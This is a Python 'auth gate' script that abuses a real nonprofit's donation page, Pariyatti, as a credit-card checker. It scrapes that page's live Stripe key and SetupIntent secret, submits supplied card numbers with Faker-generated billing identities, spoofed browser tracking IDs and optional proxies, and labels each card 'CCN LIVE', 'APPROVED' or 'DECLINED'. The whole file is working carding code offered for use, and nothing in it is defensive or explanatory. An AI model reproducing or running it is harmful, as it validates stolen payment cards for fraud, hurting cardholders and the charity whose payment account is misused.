"""
Pariyatti AUTH Gate - Uses GiveForms Stripe integration
Creates Payment Method AND confirms with SetupIntent for real authorization
"""

import requests
import random
import re
from typing import Tuple
from faker import Faker


# Pariyatti donation page with embedded Stripe
DONATE_URL = "https://pariyatti.org/donate"


def _extract_stripe_config(session: requests.Session) -> Tuple[str, str]:
    """
    Extract Stripe PK and client secret from Pariyatti donation page
    Returns (pk_live, client_secret) or (None, None) on failure
    """
    try:
        resp = session.get(DONATE_URL, timeout=15)
        if resp.status_code != 200:
            return None, None
        
        html = resp.text
        
        # Find Stripe PK
        pk_match = re.search(r'pk_live_[a-zA-Z0-9]+', html)
        pk = pk_match.group(0) if pk_match else None
        
        # Find SetupIntent client secret (for $0 auth)
        secret_patterns = [
            r'"client_secret"\s*:\s*"(seti_[^"]+)"',
            r'client_secret["\']?\s*[=:]\s*["\']?(seti_[^"\'&\s]+)',
            r'data-secret="(seti_[^"]+)"',
        ]
        client_secret = None
        for pattern in secret_patterns:
            match = re.search(pattern, html)
            if match:
                client_secret = match.group(1)
                break
        
        return pk, client_secret
    except Exception:
        return None, None


def pariyatti_auth_check(card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                         proxy: dict = None) -> Tuple[str, bool]:
    """
    Pariyatti AUTH check via Stripe SetupIntent confirmation
    Actually validates card with issuing bank (not just tokenization)
    
    Returns:
        Tuple of (status_message, proxy_alive)
    """
    fake = Faker()
    
    if len(card_yer) == 2:
        card_yer = "20" + card_yer
    
    try:
        session = requests.Session()
        session.verify = False
        if proxy:
            session.proxies = proxy
        
        session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        })
        
        # Try to get dynamic config from the donate page
        pk, client_secret = _extract_stripe_config(session)
        
        # Fallback to hardcoded PK if extraction fails
        if not pk:
            pk = "pk_live_2T8mSGhZyE3A8I2kToOFE1R9"
        
        # Generate Stripe tracking IDs
        guid = f"{random.randint(10000000, 99999999):08x}-{random.randint(1000, 9999):04x}-4{random.randint(100, 999):03x}-{random.randint(8000, 9999):04x}-{random.randint(100000000000, 999999999999):012x}"
        muid = f"{random.randint(10000000, 99999999):08x}-{random.randint(1000, 9999):04x}-4{random.randint(100, 999):03x}-{random.randint(8000, 9999):04x}-{random.randint(100000000000, 999999999999):012x}"
        sid = f"{random.randint(10000000, 99999999):08x}-{random.randint(1000, 9999):04x}-4{random.randint(100, 999):03x}-{random.randint(8000, 9999):04x}-{random.randint(100000000000, 999999999999):012x}"
        
        headers = {
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        }
        
        # Step 1: Create PaymentMethod
        pm_data = {
            'type': 'card',
            'card[number]': card_num,
            'card[exp_month]': card_mon,
            'card[exp_year]': card_yer,
            'card[cvc]': card_cvc,
            'billing_details[name]': f"{fake.first_name()} {fake.last_name()}",
            'billing_details[email]': fake.email(),
            'billing_details[address][postal_code]': fake.zipcode(),
            'billing_details[address][country]': 'US',
            'guid': guid,
            'muid': muid,
            'sid': sid,
            'payment_user_agent': 'stripe.js/v3',
            'time_on_page': str(random.randint(30000, 90000)),
            'key': pk,
        }
        
        pm_response = session.post('https://api.stripe.com/v1/payment_methods', 
                                   headers=headers, data=pm_data, timeout=20)
        pm_result = pm_response.json()
        
        if 'error' in pm_result:
            error_msg = pm_result['error'].get('message', 'Unknown error')
            error_code = pm_result['error'].get('code', '')
            decline_code = pm_result['error'].get('decline_code', '')
            
            if 'test' in error_msg.lower():
                return ("DECLINED - Live Mode Test Card", True)
            if error_code == 'incorrect_cvc':
                return ("CCN LIVE - Incorrect CVV", True)
            if error_code == 'invalid_cvc':
                return ("CCN LIVE - Invalid CVV", True)
            if error_code == 'expired_card':
                return ("DECLINED - Expired Card", True)
            if error_code == 'card_declined':
                if decline_code == 'insufficient_funds':
                    return ("CCN LIVE - Insufficient Funds", True)
                if decline_code == 'lost_card':
                    return ("DECLINED - Lost Card", True)
                if decline_code == 'stolen_card':
                    return ("DECLINED - Stolen Card", True)
                if decline_code == 'do_not_honor':
                    return ("DECLINED - Do Not Honor", True)
                return (f"DECLINED - {decline_code or error_msg[:40]}", True)
            if 'number' in error_msg.lower() or error_code == 'incorrect_number':
                return ("DECLINED - Invalid Card Number", True)
            return (f"DECLINED - {error_msg[:50]}", True)
        
        pm_id = pm_result.get('id')
        if not pm_id:
            return ("DECLINED - No PaymentMethod ID", True)
        
        card_brand = pm_result.get('card', {}).get('brand', 'unknown').upper()
        
        # Step 2: Confirm against SetupIntent (if we have client_secret)
        # This is what actually validates with the issuing bank
        if client_secret:
            # Extract SetupIntent ID from client_secret
            seti_id = client_secret.split('_secret_')[0] if '_secret_' in client_secret else None
            
            if seti_id:
                confirm_data = {
                    'payment_method': pm_id,
                    'payment_method_data[type]': 'card',
                    'payment_method_data[billing_details][address][postal_code]': fake.zipcode(),
                    'expected_payment_method_type': 'card',
                    'use_stripe_sdk': 'true',
                    'key': pk,
                    'client_secret': client_secret,
                }
                
                confirm_url = f'https://api.stripe.com/v1/setup_intents/{seti_id}/confirm'
                confirm_response = session.post(confirm_url, headers=headers, data=confirm_data, timeout=20)
                confirm_result = confirm_response.json()
                
                if 'error' in confirm_result:
                    error = confirm_result['error']
                    error_code = error.get('code', '')
                    error_msg = error.get('message', '')
                    decline_code = error.get('decline_code', '')
                    
                    if 'cvc' in error_code.lower() or 'cvv' in error_msg.lower():
                        return (f"CCN LIVE - {card_brand}", True)
                    if 'insufficient' in error_msg.lower() or decline_code == 'insufficient_funds':
                        return (f"CCN LIVE - Insufficient Funds ({card_brand})", True)
                    if decline_code:
                        return (f"DECLINED - {decline_code} ({card_brand})", True)
                    return (f"DECLINED - {error_msg[:40]} ({card_brand})", True)
                
                status = confirm_result.get('status', '')
                
                if status == 'succeeded':
                    return (f"APPROVED ✅ - {card_brand} Verified", True)
                elif status == 'requires_action':
                    return (f"3DS Required - {card_brand}", True)
                elif status == 'processing':
                    return (f"APPROVED ✅ - {card_brand} (Processing)", True)
                else:
                    return (f"DECLINED - Status: {status} ({card_brand})", True)
        
        # If no SetupIntent available, the PaymentMethod creation alone
        # is NOT sufficient proof - return as pending verification
        return (f"PENDING - {card_brand} (No auth, tokenized only)", True)
        
    except requests.exceptions.Timeout:
        return ("Error: Request timeout", False)
    except requests.exceptions.RequestException as e:
        return (f"Error: Network issue", False)
    except Exception as e:
        return (f"Error: {str(e)[:40]}", False)


def health_check() -> bool:
    """Check if gateway is responsive"""
    try:
        resp = requests.get(DONATE_URL, timeout=5)
        return resp.status_code < 500
    except:
        return False


if __name__ == "__main__":
    result, alive = pariyatti_auth_check("4000000000000002", "12", "29", "123")
    print(f"Result: {result}, Proxy OK: {alive}")
